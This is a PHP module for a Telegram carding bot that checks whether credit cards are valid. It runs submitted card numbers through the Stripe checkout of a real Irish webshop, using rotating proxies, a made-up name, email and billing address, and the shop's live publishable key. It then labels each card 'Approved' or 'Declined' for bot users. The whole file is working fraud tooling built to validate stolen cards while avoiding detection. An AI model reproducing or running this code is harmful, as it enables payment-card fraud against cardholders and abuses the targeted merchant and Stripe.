<?php
list($cmd) = explode(" ", $message);
if($cmd == "/tlv" or $cmd == ".tlv" or $cmd == "!tlv"){

$NameGater ='Trvil';
$gateway = '/tlv :'.$NameGater;

is_gateroff($NameGater);
is_premium();
deleteprm($userId);
Contador($gateway);

IS_BANNED($userId,$chatId,$message_id);
sendaction($chatId, typing);

deleteprm($userId);

$lista = substr($message, 4);

if(empty($lista)){
$lista = $r_msg;
}if(empty($lista)){
$lista = $q_msg;}

if(empty($lista)){
bot('sendMessage', [
                'chat_id' =>$chatId,
                'disable_web_page_preview' => true,
    'reply_to_message_id'=>$message_id,
    'parse_mode'=>'HTML',
                'text' =>"<b>[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gate Auth: >_ $-Security System
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gateway: <code>$NameGater</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Pasarela: <code>Stripe Auth</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Status: <code>ONLINE! </code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Format: <code>!tlv card|month|year|cvv</code>
━━━━━━━━━━━━━━━━</b>
"
                ]);
        die();
}

$tiempo_inicial = microtime(true);

$card = json_encode(Parser1($lista));
$card = json_decode($card, true);
$cc = $card["card"] ?? '';
$mes = $card["MES"] ?? '';
$ano = $card["ANO"] ?? '';
$cvv = $card["CVV"] ?? '';
$valid = $card["valid"] ?? 'ERROR';


if($valid == "ERROR" || empty($cc) || empty($mes) || empty($ano) || empty($cvv)){
reply_to($chatId,$message_id,$keyboard,"<b>Invalid format</b>");
die();
}

if(bannedbin(substr($cc, 0,6)) == true){
reply_to($chatId,$message_id,$keyboard,"<b>Bin Banned</b>.");
exit();
}

$userRankInfo = getUserRankAndInfo($userId, $username);
$Rank = $userRankInfo['rank'] ?? 'User';
$displayUsername = $userRankInfo['username'] ?? $username;

is_Antispma($userId, $chatId, $messageId, $keyboard);
    
    
$res = bininfo(substr($cc, 0,6));
$type = $res['type'] ?? 'Unknown';
$bank = $res['bank'] ?? 'Unknown';
$brand = $res['brand'] ?? 'Unknown';
$scheme = $res['level'] ?? 'Unknown';
$country = $res['country'] ?? 'Unknown';
$emoji = $res['Emoji'] ?? '';

if($scheme == 'PREPAID'){
reply_to($chatId,$message_id,$keyboard,"<b>Bin PREPAID Banned</b>.");
die();
}

$messageidtoedit1 = bot('sendMessage', [
    'chat_id' =>$chatId,
    'disable_web_page_preview' => true,
'reply_to_message_id'=>$message_id,
'parse_mode'=>'HTML',
    'text' =>"<b>[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gate Auth: >_ $-Stripe Auth
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Status: <code>WAIT A FEW SECONDS</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gateway: <code>$NameGater</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Card: <code>$cc|$mes|$ano|$cvv</code> 
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Country: <code>$country - $emoji</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Type: <code>$type - $brand - $scheme</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Bank: <code>$bank</code> 
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Checked by: <a href='tg://user?id=$userId'>$displayUsername</a>[<code>$Rank</code>]
━━━━━━━━━━━━━━━━</b>"
]);

$messageidtoedit = capture(json_encode($messageidtoedit1), '"message_id":', ',');

antisppre($userId);
antispFree($userId);
$rotate = rotate();
$socks5 = socks5();

$maxRetries = 5;
$retries = 0;
$success = false;
$message = '';
$message1 = '';
$result = '';
$lastError = '';

while ($retries < $maxRetries && !$success) {
    $socks5 = socks5();
    $rotate = rotate();
    
    bot('editMessageText',[
        'chat_id'=>$chatId,
        'disable_web_page_preview' => true,
        'message_id'=>$messageidtoedit,
        'text'=>"<b>[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gate Auth: >_ $-Stripe Auth
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Status: <code>PROCESSING... (Attempt ".($retries+1)."/$maxRetries)</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gateway: <code>$NameGater</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Card: <code>$cc|$mes|$ano|$cvv</code> 
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Country: <code>$country - $emoji</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Type: <code>$type - $brand - $scheme</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Bank: <code>$bank</code> 
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Checked by: <a href='tg://user?id=$userId'>$displayUsername</a>[<code>$Rank</code>]
━━━━━━━━━━━━━━━━</b>",
    'parse_mode'=>'html',
    'reply_to_message_id'=> $message_id]);

    $firstname = 'Michael';
    $lastname = 'Tommas';
    $ran = rand(100,900);
    $email = $firstname.$lastname.$ran.'@gmail.com';

    $cookies = tempnam(sys_get_temp_dir(), 'cookie');

    $ch = curl_init();
    $socks5_trimmed = trim($socks5 ?? '');
    $rotate_trimmed = trim($rotate ?? '');
    
    if (!empty($socks5_trimmed)) {
        curl_setopt($ch, CURLOPT_PROXY, $socks5_trimmed);
        $proxyParts = explode(':', $socks5_trimmed);
        $proxyPort = isset($proxyParts[1]) ? (int)$proxyParts[1] : 0;
        if (in_array($proxyPort, [1080, 1081, 9050, 9150])) {
            curl_setopt($ch, CURLOPT_PROXYTYPE, CURLPROXY_SOCKS5);
        } else {
            curl_setopt($ch, CURLOPT_PROXYTYPE, CURLPROXY_HTTP);
        }
        if (!empty($rotate_trimmed)) {
            curl_setopt($ch, CURLOPT_PROXYUSERPWD, $rotate_trimmed);
        }
    }
    curl_setopt($ch, CURLOPT_URL, 'https://www.munstertint.ie/.wf_graphql/csrf');
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_HEADER, 1);
    curl_setopt($ch, CURLOPT_TIMEOUT, 45);
    curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 20);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, false);
    curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);
    curl_setopt($ch, CURLOPT_CUSTOMREQUEST, 'POST');
    curl_setopt($ch, CURLOPT_HTTPHEADER, [
        'authority: www.munstertint.ie',
        'accept: */*',
        'accept-language: es-ES,es;q=0.9',
        'cache-control: no-cache',
        'origin: https://www.munstertint.ie',
        'referer: https://www.munstertint.ie/product/headlight-restoration',
        'user-agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
        'x-requested-with: XMLHttpRequest',
    ]);
    curl_setopt($ch, CURLOPT_COOKIEFILE, $cookies);
    curl_setopt($ch, CURLOPT_COOKIEJAR, $cookies);
    $result = curl_exec($ch);
    $curlError = curl_error($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);

    if (empty($result) || $curlError || $httpCode == 0) {
        $lastError = $curlError ?: "HTTP $httpCode";
        $retries++;
        if (file_exists($cookies)) unlink($cookies);
        usleep(800000);
        continue;
    }

    $csrf = trim(strip_tags(getStr($result, 'set-cookie: wf-csrf=', ';')));
    $csrf_sig = trim(strip_tags(getStr($result, 'set-cookie: wf-csrf.sig=', ';')));

    if (empty($csrf)) {
        $retries++;
        if (file_exists($cookies)) unlink($cookies);
        usleep(500000);
        continue;
    }

    $ch = curl_init();
    if (!empty($socks5)) {
        curl_setopt($ch, CURLOPT_PROXY, $socks5);
        if (!empty($rotate)) {
            curl_setopt($ch, CURLOPT_PROXYUSERPWD, $rotate);
        }
    }
    curl_setopt($ch, CURLOPT_URL, 'https://www.munstertint.ie/.wf_graphql/apollo');
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_HEADER, 1);
    curl_setopt($ch, CURLOPT_TIMEOUT, 30);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_CUSTOMREQUEST, 'POST');
    curl_setopt($ch, CURLOPT_HTTPHEADER, [
        'authority: www.munstertint.ie',
        'accept: */*, application/json',
        'accept-language: es-ES,es;q=0.9',
        'cache-control: no-cache',
        'content-type: application/json',
        'cookie: wf-csrf='.$csrf.'; wf-csrf.sig='.$csrf_sig.'',
        'origin: https://www.munstertint.ie',
        'pragma: no-cache',
        'referer: https://www.munstertint.ie/product/headlight-restoration',
        'user-agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Safari/537.36',
        'x-wf-csrf: '.$csrf.'',
    ]);
    curl_setopt($ch, CURLOPT_POSTFIELDS, '[{"operationName":"AddToCart","variables":{"skuId":"631b3bec8fb21bab72be9529","count":1,"buyNow":false},"query":"mutation AddToCart($skuId: String!, $count: Int!, $buyNow: Boolean) {\\n  ecommerceAddToCart(sku: $skuId, count: $count, buyNow: $buyNow) {\\n    ok\\n    itemId\\n    itemCount\\n    itemPrice {\\n      unit\\n      decimalValue\\n      __typename\\n    }\\n    __typename\\n  }\\n}\\n"}]');
    curl_setopt($ch, CURLOPT_COOKIEFILE, $cookies);
    curl_setopt($ch, CURLOPT_COOKIEJAR, $cookies);
    $result = curl_exec($ch);
    curl_close($ch);

    if (empty($result)) {
        $retries++;
        if (file_exists($cookies)) unlink($cookies);
        continue;
    }

    $order = trim(strip_tags(getStr($result, 'set-cookie: wf-order-id=', ';')));
    $order_sig = trim(strip_tags(getStr($result, 'set-cookie: wf-order-id.sig=', ';')));

    $ch = curl_init();
    if (!empty($socks5)) {
        curl_setopt($ch, CURLOPT_PROXY, $socks5);
        if (!empty($rotate)) {
            curl_setopt($ch, CURLOPT_PROXYUSERPWD, $rotate);
        }
    }
    curl_setopt($ch, CURLOPT_URL, 'https://munstertint.ie/checkout');
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_TIMEOUT, 30);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_CUSTOMREQUEST, 'GET');
    curl_setopt($ch, CURLOPT_HTTPHEADER, [
        'authority: www.munstertint.ie',
        'referer: https://www.munstertint.ie/product/headlight-restoration',
        'user-agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Safari/537.36',
        'Cookie: wf-order-id='.$order.'; wf-order-id.sig='.$order_sig.'; wf-csrf='.$csrf.';wf-csrf.sig='.$csrf_sig.'',
    ]);
    curl_setopt($ch, CURLOPT_COOKIEFILE, $cookies);
    curl_setopt($ch, CURLOPT_COOKIEJAR, $cookies);
    $result = curl_exec($ch);
    curl_close($ch);

    $ch = curl_init();
    if (!empty($socks5)) {
        curl_setopt($ch, CURLOPT_PROXY, $socks5);
        if (!empty($rotate)) {
            curl_setopt($ch, CURLOPT_PROXYUSERPWD, $rotate);
        }
    }
    curl_setopt($ch, CURLOPT_URL, 'https://www.munstertint.ie/.wf_graphql/apollo');
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_TIMEOUT, 30);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_CUSTOMREQUEST, 'POST');
    curl_setopt($ch, CURLOPT_HTTPHEADER, [
        'authority: www.munstertint.ie',
        'accept: */*, application/json',
        'accept-language: es-ES,es;q=0.9',
        'cache-control: no-cache',
        'content-type: application/json',
        'cookie: wf-csrf='.$csrf.'; wf-csrf.sig='.$csrf_sig.'',
        'origin: https://www.munstertint.ie',
        'pragma: no-cache',
        'referer: https://www.munstertint.ie/product/headlight-restoration',
        'user-agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Safari/537.36',
        'x-wf-csrf: '.$csrf.'',
    ]);
    curl_setopt($ch, CURLOPT_POSTFIELDS, '[{"operationName":"CheckoutUpdateOrderAddress","variables":{"type":"billing","name":"'.$firstname.' '.$lastname.'","address_line1":"203 West Washington Street","address_line2":null,"address_city":"Oswego","address_state":"Illinois","address_zip":"60543","address_country":"US"},"query":"mutation CheckoutUpdateOrderAddress($type: String!, $name: String, $address_line1: String, $address_line2: String, $address_city: String, $address_state: String, $address_country: String, $address_zip: String) {\n  ecommerceUpdateAddress(type: $type, addressee: $name, line1: $address_line1, line2: $address_line2, city: $address_city, state: $address_state, country: $address_country, postalCode: $address_zip) {\n    ok\n    __typename\n  }\n}\n"}]');
    curl_setopt($ch, CURLOPT_COOKIEFILE, $cookies);
    curl_setopt($ch, CURLOPT_COOKIEJAR, $cookies);
    $result = curl_exec($ch);
    curl_close($ch);

    $ch = curl_init();
    if (!empty($socks5)) {
        curl_setopt($ch, CURLOPT_PROXY, $socks5);
        if (!empty($rotate)) {
            curl_setopt($ch, CURLOPT_PROXYUSERPWD, $rotate);
        }
    }
    curl_setopt($ch, CURLOPT_URL, 'https://www.munstertint.ie/.wf_graphql/apollo');
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_TIMEOUT, 30);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_CUSTOMREQUEST, 'POST');
    curl_setopt($ch, CURLOPT_HTTPHEADER, [
        'authority: www.munstertint.ie',
        'accept: */*, application/json',
        'accept-language: es-ES,es;q=0.9',
        'cache-control: no-cache',
        'content-type: application/json',
        'cookie: wf-csrf='.$csrf.'; wf-csrf.sig='.$csrf_sig.'',
        'origin: https://www.munstertint.ie',
        'pragma: no-cache',
        'referer: https://www.munstertint.ie/product/headlight-restoration',
        'user-agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Safari/537.36',
        'x-wf-csrf: '.$csrf.'',
    ]);
    curl_setopt($ch, CURLOPT_POSTFIELDS, '[{"operationName":"CheckoutUpdateOrderIdentity","variables":{"email":"'.$email.'"},"query":"mutation CheckoutUpdateOrderIdentity($email: String) {\n  ecommerceUpdateIdentity(email: $email) {\n    ok\n    __typename\n  }\n}\n"},{"operationName":"CheckoutUpdateOrderAddress","variables":{"type":"billing","name":"'.$firstname.' '.$lastname.'","address_line1":"203 West Washington Street","address_line2":null,"address_city":"Oswego","address_state":"Illinois","address_zip":"60543","address_country":"US"},"query":"mutation CheckoutUpdateOrderAddress($type: String!, $name: String, $address_line1: String, $address_line2: String, $address_city: String, $address_state: String, $address_country: String, $address_zip: String) {\n  ecommerceUpdateAddress(type: $type, addressee: $name, line1: $address_line1, line2: $address_line2, city: $address_city, state: $address_state, country: $address_country, postalCode: $address_zip) {\n    ok\n    __typename\n  }\n}\n"}]');
    curl_setopt($ch, CURLOPT_COOKIEFILE, $cookies);
    curl_setopt($ch, CURLOPT_COOKIEJAR, $cookies);
    $result = curl_exec($ch);
    curl_close($ch);

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, 'https://api.stripe.com/v1/payment_methods');
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_TIMEOUT, 30);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_CUSTOMREQUEST, 'POST');
    curl_setopt($ch, CURLOPT_HTTPHEADER, [
        'user-agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Safari/537.36',
    ]);
    curl_setopt($ch, CURLOPT_POSTFIELDS, 'type=card&billing_details[name]=Nuss+Sioo&billing_details[email]=jusdasqww%40hotmail.com&billing_details[address][line1]=1895+Tennessee+73&billing_details[address][city]=Newport&billing_details[address][state]=Tennessee&billing_details[address][country]=US&billing_details[address][postal_code]=37821&card[number]='.$cc.'&card[cvc]='.$cvv.'&card[exp_month]='.$mes.'&card[exp_year]='.$ano.'&guid=a9de4793-2622-49ae-b907-b7c991da52552f4b5a&muid=e23eed04-c3e9-4d84-b5e9-896ec25b764a585749&sid=9792edf3-32f3-4e29-96bd-7cb63fb12c87c083cc&pasted_fields=number&payment_user_agent=stripe.js%2Fe3bcb11bc8%3B+stripe-js-v3%2Fe3bcb11bc8%3B+split-card-element&time_on_page=702906&key=pk_live_nyPnaDuxaj8zDxRbuaPHJjip&_stripe_account=acct_1JefkLABGU2X3g66&_stripe_version=2020-03-02');
    curl_setopt($ch, CURLOPT_COOKIEFILE, $cookies);
    curl_setopt($ch, CURLOPT_COOKIEJAR, $cookies);
    $result = curl_exec($ch);
    curl_close($ch);

    $id = trim(getStr($result, '"id": "', '"'));

    if (empty($id)) {
        $message = 'Stripe API Error';
        $message1 = 'Could not create payment method';
        $retries++;
        if (file_exists($cookies)) unlink($cookies);
        continue;
    }

    $ch = curl_init();
    if (!empty($socks5)) {
        curl_setopt($ch, CURLOPT_PROXY, $socks5);
        if (!empty($rotate)) {
            curl_setopt($ch, CURLOPT_PROXYUSERPWD, $rotate);
        }
    }
    curl_setopt($ch, CURLOPT_URL, 'https://www.munstertint.ie/.wf_graphql/apollo');
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_TIMEOUT, 30);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_CUSTOMREQUEST, 'POST');
    curl_setopt($ch, CURLOPT_HTTPHEADER, [
        'authority: www.munstertint.ie',
        'accept: */*, application/json',
        'accept-language: es-ES,es;q=0.9',
        'cache-control: no-cache',
        'content-type: application/json',
        'cookie: wf-csrf='.$csrf.'; wf-csrf.sig='.$csrf_sig.'',
        'origin: https://www.munstertint.ie',
        'pragma: no-cache',
        'referer: https://www.munstertint.ie/product/headlight-restoration',
        'user-agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Safari/537.36',
        'x-wf-csrf: '.$csrf.'',
    ]);
    curl_setopt($ch, CURLOPT_POSTFIELDS, '[{"operationName":"CheckoutUpdateStripePaymentMethod","variables":{"paymentMethod":"'.$id.'"},"query":"mutation CheckoutUpdateStripePaymentMethod($paymentMethod: String!) {\n  ecommerceStoreStripePaymentMethod(paymentMethod: $paymentMethod) {\n    ok\n    __typename\n  }\n}\n"}]');
    curl_setopt($ch, CURLOPT_COOKIEFILE, $cookies);
    curl_setopt($ch, CURLOPT_COOKIEJAR, $cookies);
    $result = curl_exec($ch);
    curl_close($ch);

    if (file_exists($cookies)) unlink($cookies);

    $message = trim(getStr($result, '"message":"', '"'));
    $message1 = trim(getStr($result, '"stripeMessage":"', '"'));
    
    if (!empty($result) && (!empty($message) || !empty($message1) || strpos($result, '"ok":true') !== false)) {
        $success = true;
        break;
    } else {
        $retries++;
        usleep(500000);
    }
}

$tiempo_final = microtime(true);
$tiempo = $tiempo_final - $tiempo_inicial;
$tiempo = substr($tiempo, 0, 4);

if (!$success && empty($message) && empty($message1)) {
    $message = 'Connection Error';
    $message1 = !empty($lastError) ? "Retry limit ($maxRetries): $lastError" : 'All retries failed - Check proxies';
}

if (empty($message)) $message = 'No response';
if (empty($message1)) $message1 = 'N/A';

$res_live = array(
"Your card's security code is invalid",
"Your card's security code is incorrect.",
"Your card's security code is invalid"
);

if(in_array($message1, $res_live)){
    $status = "Approved!";
    $response = "$message";
}elseif(!empty($result) && substr_count($result, '"ok":true,')){
    $status = "Approved!";
    $response = "Approved!";
}else{
    $status = "[ DECLINED ]";
    $response = "$message ($message1)";
}

bot('editMessageText',[
    'chat_id'=>$chatId,
    'disable_web_page_preview' => true,
    'message_id'=>$messageidtoedit,
    'text'=>"<b>[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Gate Auth: >_ $-Stripe Auth
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Card: <code>$cc|$mes|$ano|$cvv</code> 
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Status: <code>$status</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Response: <code>$response</code>
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Country: <code>$country - $emoji</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Type: <code>$type - $brand - $scheme</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Bank: <code>$bank</code> 
━━━━━━━━━━━━━━━━
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Card Check info: Proxy: <code>".(!empty($socks5) ? "Active" : "Direct")."</code> 
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Time: <code>$tiempo</code> | Gate: <code>$NameGater</code>
[<a href='https://t.me/IRUMACHK_BOT/35'>ϟ</a>] Checked by: <a href='tg://user?id=$userId'>$displayUsername</a>[<code>$Rank</code>]
━━━━━━━━━━━━━━━━</b>",
'parse_mode'=>'html',
'reply_to_message_id'=> $message_id]);


}

?>
